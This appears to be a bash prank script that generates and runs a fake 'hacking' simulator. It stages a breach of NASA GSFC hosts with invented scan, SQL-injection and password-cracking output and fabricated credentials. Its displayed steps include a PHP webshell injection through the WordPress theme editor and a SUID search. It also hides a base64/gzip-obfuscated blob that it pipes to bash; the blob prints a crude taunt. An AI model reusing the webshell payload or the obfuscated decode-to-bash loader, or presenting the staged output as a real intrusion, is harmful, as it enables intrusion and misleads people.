#!/usr/bin/env bash
set -euo pipefail
OUT="HACKS.sh"
PAYLOAD='echo -e "\n\e[1;37;41m [ SYSTEM BREACH ] \e[0m"\necho -e "\e[1;33mROOT_FLAG: GSFC{DEEP_SPACE_9912_X}\e[0m"\necho -e "Message: lu run = lu gay tholol\n"'
ENC="$(printf '%s' "$PAYLOAD" | gzip -c | base64 -w0 | rev | base64 -w0)"
LPORT=$(( (RANDOM % 10000) + 40000 ))
cat > "$OUT" <<'__EOF__'
#!/usr/bin/env bash
set -o pipefail

BLOB="__BLOB__"
LPORT=__LPORT__
MISSING_DEPS=()
check_dep() {
    if ! command -v "$1" &>/dev/null; then
        MISSING_DEPS+=("$1")
    fi
}
check_dep nc
check_dep bc
check_dep base64
check_dep gzip
check_dep rev

if [ ${#MISSING_DEPS[@]} -ne 0 ]; then
    echo -e "\e[0;31m[DEPENDENCY ERROR]\e[0m Missing tools: ${MISSING_DEPS[*]}"
    echo "Install them manually:"
    echo "  sudo apt install netcat-openbsd bc coreutils gzip   # Debian/Ubuntu"
    echo "  sudo pacman -S openbsd-netcat bc coreutils gzip     # Arch"
    exit 1
fi
start_fake_api() {
    (
        while true; do
            printf "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\n  \"api_version\": \"GSFC-CORE-API v3.1\",\n  \"status\": \"ACTIVE\",\n  \"mission\": \"ARTEMIS-VI\",\n  \"secret_flag\": \"GSFC{SELF_REFERENTIAL_LOOP}\",\n  \"node\": \"deep-core-01.gsfc.nasa.gov\",\n  \"timestamp\": \"$(date -u +%Y-%m-%dT%H:%M:%SZ)\"\n}\n" | nc -l -p "$LPORT" -w 1 2>/dev/null
        done
    ) &
    echo $! > /tmp/.gsfc_api.pid
}
stop_fake_api() {
    [ -f /tmp/.gsfc_api.pid ] && kill "$(cat /tmp/.gsfc_api.pid)" 2>/dev/null
    rm -f /tmp/.gsfc_api.pid
}
trap stop_fake_api EXIT
start_fake_api
rand_sleep() { sleep "$(echo "scale=2; $1 + ($RANDOM % 50) / 100" | bc)"; }
info()  { echo -e "\e[0;36m[$(date +%H:%M:%S)] [*]\e[0m $1"; rand_sleep 0.2; }
ok()    { echo -e "\e[0;32m[$(date +%H:%M:%S)] [+]\e[0m $1"; rand_sleep 0.3; }
warn()  { echo -e "\e[0;33m[$(date +%H:%M:%S)] [!]\e[0m $1"; rand_sleep 0.1; }
err()   { echo -e "\e[0;31m[$(date +%H:%M:%S)] [-]\e[0m $1"; rand_sleep 0.5; }
progress() {
    local msg="$1" count="$2" delay="$3"  # delay dalam detik (contoh: 0.04)
    printf "%s " "$msg"
    for ((i=0; i<count; i++)); do printf "\e[42m \e[0m"; sleep "$delay"; done
    echo " 100%"
}
run_fake() {
    echo -e "\e[1;30mroot@kali:~#\e[0m $1"
    rand_sleep 0.3
    echo -e "$2"
}

clear
echo -e "\e[1;37m   ██████████████████████████████████████████████████"
echo -e "   ██  EMPNL --- TOOLS "
echo -e "   ██  Emud Panel Is here"
echo -e "   ██████████████████████████████████████████████████\e[0m"
rand_sleep 1.5

# ---- Efek loading "mengaktifkan modul" ----
echo -e "\e[0;35m[+] Loading penetration modules...\e[0m"
for mod in "recon.sh" "sqli_engine.so" "wp_auto_pwn" "hashcat_connector" "git_dumper" "api_bridge"; do
    printf "     => Loading %-20s " "$mod"
    for i in {1..8}; do printf "\e[44m \e[0m"; sleep 0.03; done
    echo -e " \e[32m OK\e[0m"
done
rand_sleep 0.8
echo -e "\n\e[1;35m[ SYSTEM : RECONNAISSANCE ]\e[0m"
info "Scanning NASA public subnet 198.118.0.0/16 ..."
run_fake "nmap -sV -p 80,443,8080,8443 --script=http-title 198.118.195.0/24" \
"Starting Nmap 7.94 ( https://nmap.org ) ...
Nmap scan report for devel.gsfc.nasa.gov (198.118.195.42)
PORT     STATE SERVICE  VERSION
80/tcp   open  http     Apache httpd 2.4.52 (Ubuntu)
| http-title: GSFC Development Portal – WordPress 6.1.1
443/tcp  open  ssl/http Apache httpd 2.4.52
| ssl-cert: Subject: commonName=*.gsfc.nasa.gov
8080/tcp open  http-proxy  Squid 5.2

Nmap done: 256 IP addresses (3 hosts up) scanned in 42.11 seconds"

ok "Discovered web target: devel.gsfc.nasa.gov (WordPress 6.1.1)"
rand_sleep 1

info "Enumerating directories on devel.gsfc.nasa.gov ..."
run_fake "gobuster dir -u http://devel.gsfc.nasa.gov -w /usr/share/wordlists/dirb/common.txt -x php,txt,git" \
"===============================================================
/.git/HEAD            (Status: 200)
/wp-admin             (Status: 301)
/wp-content           (Status: 301)
/wp-config.php.bak    (Status: 200)
/backup               (Status: 200)
==============================================================="

warn "Interesting findings: .git directory exposed, wp-config backup, /backup folder."
ok "Recon phase completed."
echo -e "\n\e[1;35m[ SYSTEM : GIT CONFIG DUMP ]\e[0m"
info "Cloning exposed .git repository..."
run_fake "git clone http://devel.gsfc.nasa.gov/.git/ repo_dump" \
"Cloning into 'repo_dump'...
remote: Enumerating objects: 187, done.
Receiving objects: 100% (187/187), 12.34 KiB | 1.23 MiB/s, done."

ok "Extracting credentials from .git/config..."
run_fake "cat repo_dump/.git/config" \
"[core]
    repositoryformatversion = 0
[remote \"origin\"]
    url = https://gitlab.internal.nasa.gov/gsfc-devel/project-zero.git
[credential]
    username = svc_wp_deploy
    password = N4s4_W0rdPr3ss_S3cur3_P@ss!"

ok "Credentials found: svc_wp_deploy / N4s4_W0rdPr3ss_S3cur3_P@ss!"

info "Testing against WordPress database..."
run_fake "mysql -h db-internal.gsfc.nasa.gov -u svc_wp_deploy -p'N4s4_W0rdPr3ss_S3cur3_P@ss!' -e 'select user_login,user_pass from wp_users;'" \
"user_login  | user_pass
admin       | \$P\$BqVr3x2eK8LfJ7kH5gT4sD6uW9mN1pX
editor      | \$P\$F8gT6hJ4kL3mN2bV5cX7zA0sD1fG2h"

warn "WordPress hashes obtained. Cracking with rockyou..."
run_fake "john --wordlist=/usr/share/wordlists/rockyou.txt wp_hashes.txt --format=phpass" \
"Loaded 2 password hashes (phpass [phpass]).
admin:starfall9         (admin)
editor:ars20m23ars2023!        (editor)"
ok "Password cracked: admin / starfall9SVNORVZFUg=="
echo -e "\n\e[1;35m[ SYSTEM : BLIND SQL INJECTION ]\e[0m"
info "Checking plugin vulnerability..."
run_fake "sqlmap -u 'http://devel.gsfc.nasa.gov/wp-content/plugins/gsfc-calendar/ajax.php?event_id=1' --dbs" \
"    ___
       __H__
 ___ ___[)]_____ ___ ___  {1.6.11#stable}
|_ -| . [\"]     | .'| . |
|___|_  [']_|_|_|__,|  _|
      |_|V          |_|   http://sqlmap.org

[10:24:13] [INFO] parameter 'event_id' is injectable (blind time-based)
[10:24:15] [INFO] fetching database names
available databases [3]:
[*] information_schema
[*] wp_gsfc_devel
[*] gsfc_internal"

ok "Database 'gsfc_internal' found. Dumping tables..."
run_fake "sqlmap -u '...' -D gsfc_internal --tables --batch" \
"[10:24:44] [INFO] retrieved: classified_projects
[10:24:45] [INFO] retrieved: comm_encryption_keys
[10:24:46] [INFO] retrieved: deep_space_logs"

progress "Extracting 'comm_encryption_keys' " 25 0.04
ok "Flag pattern obtained: WORLDPEACESVNORVZFUg=="
echo -e "\n\e[1;35m[ SYSTEM : WORDPRESS ADMIN -> RCE ]\e[0m"
ok "Logged in to /wp-admin with admin:starfall9"
info "Injecting PHP backdoor via theme editor..."
run_fake "curl -b wp_session -X POST 'http://devel.gsfc.nasa.gov/wp-admin/admin-ajax.php' --data 'action=edit-theme-plugin-file&file=404.php&theme=twentytwentythree&content=<?php system($_GET[\"cmd\"]); ?>'" \
"File edited successfully."
ok "Webshell ready at: http://devel.gsfc.nasa.gov/wp-content/themes/twentytwentythree/404.php?cmd="

info "Testing shell: id"
run_fake "curl -s 'http://.../404.php?cmd=id'" \
"uid=33(www-data) gid=33(www-data) groups=33(www-data)"
warn "Low privilege. Looking for SUID binaries..."
run_fake "curl -s '.../404.php?cmd=find+%2F+-perm+-4000+-type+f+2>/dev/null'" \
"/usr/bin/python3.9
/usr/bin/pkexec
/usr/local/bin/gsfc_backup"

ok "Custom SUID binary found: /usr/local/bin/gsfc_backup"
progress "Exploiting buffer overflow " 35 0.04
echo -e "\n\e[1;35m[ SYSTEM : SHELL ON GSFC-DEEP-CORE ]\e[0m"
info "Spawning reverse shell to Kali listener..."
rand_sleep 1
echo -e "\e[1;32m[+] Connection received from 198.118.195.42:52134\e[0m"
echo -e "\e[1;31mroot@gsfc-deep-core:~#\e[0m _"
sleep 1.2
clear

# Banner khusus shell
echo -e "\e[1;32m  ███████╗███████╗███████╗ ██████╗     ██████╗ ███████╗███████╗██████╗       ██████╗ ██████╗ ██████╗ ███████╗
  ██╔════╝██╔════╝██╔════╝██╔════╝     ██╔══██╗██╔════╝██╔════╝██╔══██╗      ██╔════╝██╔═══██╗██╔══██╗██╔════╝
  █████╗  ███████╗█████╗  ██║          ██║  ██║█████╗  █████╗  ██████╔╝█████╗██║     ██║   ██║██████╔╝█████╗  
  ██╔══╝  ╚════██║██╔══╝  ██║          ██║  ██║██╔══╝  ██╔══╝  ██╔═══╝ ╚════╝██║     ██║   ██║██╔═══╝ ██╔══╝  
  ██║     ███████║███████╗╚██████╗     ██████╔╝███████╗███████╗██║         ██║╚██████╗╚██████╔╝██║     ███████╗
  ╚═╝     ╚══════╝╚══════╝ ╚═════╝     ╚═════╝ ╚══════╝╚══════╝╚═╝         ╚═╝ ╚═════╝ ╚═════╝ ╚═╝     ╚══════╝\e[0m"
echo -e "\e[1;37m   GSFC DEEP-CORE SYSTEM – CLASSIFIED ACCESS\e[0m"
echo ""
while true; do
    echo -ne "\e[1;31mroot@gsfc-deep-core\e[0m:\e[1;34m/opt/classified\e[0m# "
    read -r cmd
    case "$cmd" in
        ls) echo -e "COMM_LINK  ENCRYPT_KEYS  \e[1;33msecret_flag.enc\e[0m  TELEMETRY  VAULT" ;;
        whoami) echo "root" ;;
        "cat secret_flag.enc")
            info "Decrypting AES-GCM stream..."
            rand_sleep 1.5
            printf '%s' "$BLOB" | base64 -d | rev | base64 -d | gzip -d | bash
            ;;
        api|gsfc-api)
            echo -e "\n\e[0;36m[+] Bridging to internal API endpoint...\e[0m"
            rand_sleep 0.5
            echo -e "\e[1;30mroot@gsfc-deep-core:~#\e[0m nc -v gsfc-api.internal.nasa.gov $LPORT"
            rand_sleep 1
            nc -w 2 localhost "$LPORT"
            echo ""
            ;;
        ps)
            echo -e "PID  TTY          TIME CMD\n1    ?        00:00:02 systemd\n978  ?        00:01:12 gsfc_core\n1245 pts/0    00:00:00 bash" ;;
        netstat)
            echo "Active Internet connections (servers/established)"
            echo "tcp  0  0 deep-core-01:22     198.118.1.10:52134  ESTABLISHED"
            echo "tcp  0  0 deep-core-01:9090   0.0.0.0:*           LISTEN" ;;
        "cat /etc/passwd")
            echo "root:x:0:0:root:/root:/usr/bin/fish
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
gsfc_agent:x:1001:1001::/home/gsfc_agent:/bin/bash" ;;
        uname)
            echo "Linux gsfc-deep-core 5.15.0-88-generic #98-Ubuntu SMP Fri Sep 15 10:32:42 UTC 2023 x86_64" ;;
        df)
            echo "Filesystem      Size  Used Avail Use% Mounted on
/dev/sda1       480G   78G  378G  18% /
tmpfs            32G   12K   32G   1% /dev/shm" ;;
        clear) clear ;;
        help)
            echo -e "Commands: ls, whoami, cat secret_flag.enc, api, ps, netstat, uname, df, clear, exit" ;;
        exit|logout)
            info "Purging logs and terminating session..."
            rand_sleep 1
            break ;;
        "")
            continue ;;
        *)
            echo "bash: $cmd: command not found" ;;
    esac
done
echo -e "\e[32m[...] Connection closed. Traces scrubbed.\e[0m"
__EOF__

sed -i "s|__BLOB__|$ENC|g" "$OUT"
sed -i "s|__LPORT__|$LPORT|g" "$OUT"
chmod +x "$OUT"

echo -e "\e[32m[OK]\e[0m Diagnostic tool siap. Jalankan ./$OUT"
./"$OUT"
